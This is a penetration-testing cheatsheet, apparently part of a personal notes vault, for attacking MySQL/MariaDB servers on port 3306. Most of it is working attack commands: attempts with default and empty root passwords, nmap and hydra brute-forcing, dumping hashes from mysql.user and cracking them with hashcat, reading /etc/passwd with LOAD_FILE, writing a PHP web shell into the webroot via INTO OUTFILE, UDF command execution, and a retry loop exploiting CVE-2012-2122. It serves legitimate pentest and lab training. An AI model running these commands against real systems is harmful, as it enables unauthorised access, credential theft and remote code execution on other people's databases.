---
tags: [pentest, cheatsheet, mysql, mariadb, database, service, both]
port: 3306
phase: reference
---
# MySQL / MariaDB (3306)

[[09 - Service Cheatsheets/00 - README|Folder index]]

## Attacker Mindset

MySQL/MariaDB. Check default/weak creds first — `root` with no password or `root:root` still show up. With the **FILE** privilege you get `LOAD_FILE()` (read files) and `INTO OUTFILE`/`DUMPFILE` (write files) → drop a **web shell into the webroot** for RCE, subject to `secure_file_priv`. Superuser + writable plugin dir → **UDF RCE** (`lib_mysqludf_sys` → `sys_exec`). Grab password hashes from `mysql.user`. Watch for the classic **CVE-2012-2122** auth bypass. **Common attack vectors:** default/weak creds, `INTO OUTFILE` webshell write, `LOAD_FILE` file read, UDF command execution, hash dump + crack, SQLi from the app layer, SSRF-to-localhost for trust auth.

## Connect

```bash
mysql -h $IP -u root -p            # prompts for password
mysql -h $IP -u root               # try no password
mysql -h $IP -u root -p'' -D mysql # empty password, select db
mariadb -h $IP -u root -p          # MariaDB client (same protocol)
mysql -h $IP -u root --skip-ssl    # disable client TLS requirement (see Troubleshooting)
```

## Troubleshooting

```text
ERROR 2026 (HY000): TLS/SSL error: SSL is required, but the server does not support it
```
Client-side, not the target. Recent MySQL/MariaDB clients default to requiring TLS; old HTB servers offer only plaintext, so the client aborts before authenticating. Fix by disabling the client's TLS requirement:

```bash
mysql -h $IP -u root --skip-ssl
mysql -h $IP -u root --ssl-mode=DISABLED   # equivalent (MySQL 8 client)
```

## Enumerate

```bash
nmap -sV -sC -p 3306 $IP
nmap -p 3306 --script mysql-info,mysql-empty-password,mysql-users,mysql-databases,mysql-variables $IP
nmap -p 3306 --script mysql-brute $IP
```

## Key queries

```sql
SELECT version();                 -- MySQL vs MariaDB + version
SELECT current_user(), user();
SELECT @@secure_file_priv;        -- '' = write anywhere; NULL = file writes disabled
SELECT @@version_compile_os, @@datadir, @@plugin_dir;
SHOW DATABASES;  USE <db>;  SHOW TABLES;
SELECT user, authentication_string FROM mysql.user;   -- MySQL 5.7+/8
SELECT user, password FROM mysql.user;                -- older MySQL / MariaDB
SHOW GRANTS;                      -- check for FILE / SUPER / ALL PRIVILEGES
```

## File read / write (FILE privilege)

```sql
SELECT LOAD_FILE('/etc/passwd');
-- Web shell into webroot (needs FILE priv + permissive secure_file_priv)
SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/sh.php';
```

## Command execution (RCE)

```text
- INTO OUTFILE webshell (above) if you can reach a webroot.
- UDF: upload lib_mysqludf_sys.so to @@plugin_dir, CREATE FUNCTION sys_exec ... → run OS commands as the mysql user.
- MSF: exploit/multi/mysql/mysql_udf_payload, auxiliary/scanner/mysql/mysql_* (login, hashdump, schemadump).
```

## Crack captured hashes

```bash
# mysql.user hashes → hashcat:
hashcat -m 300 hashes.txt rockyou.txt     # MySQL 4.1+ / 5.x / 8 (SHA1, *HEX)
hashcat -m 200 hashes.txt rockyou.txt     # old MySQL323
```

## Brute-force

```bash
hydra -l root -P passwords.txt mysql://$IP
nmap -p 3306 --script mysql-brute $IP
```

## Notable CVE

- **CVE-2012-2122** — MySQL/MariaDB auth bypass: repeatedly retrying a login sometimes authenticates with a wrong password. `for i in $(seq 1 1000); do mysql -h $IP -u root --password=wrong 2>/dev/null; done`

> Related: [[06 - Gaining Access/29 - SQLMap|SQLMap]] (app-layer SQLi) · [[20 - Hashcat Mode IDs]] (modes 200/300) · [[06 - Gaining Access/01 - THC Hydra|Hydra]]
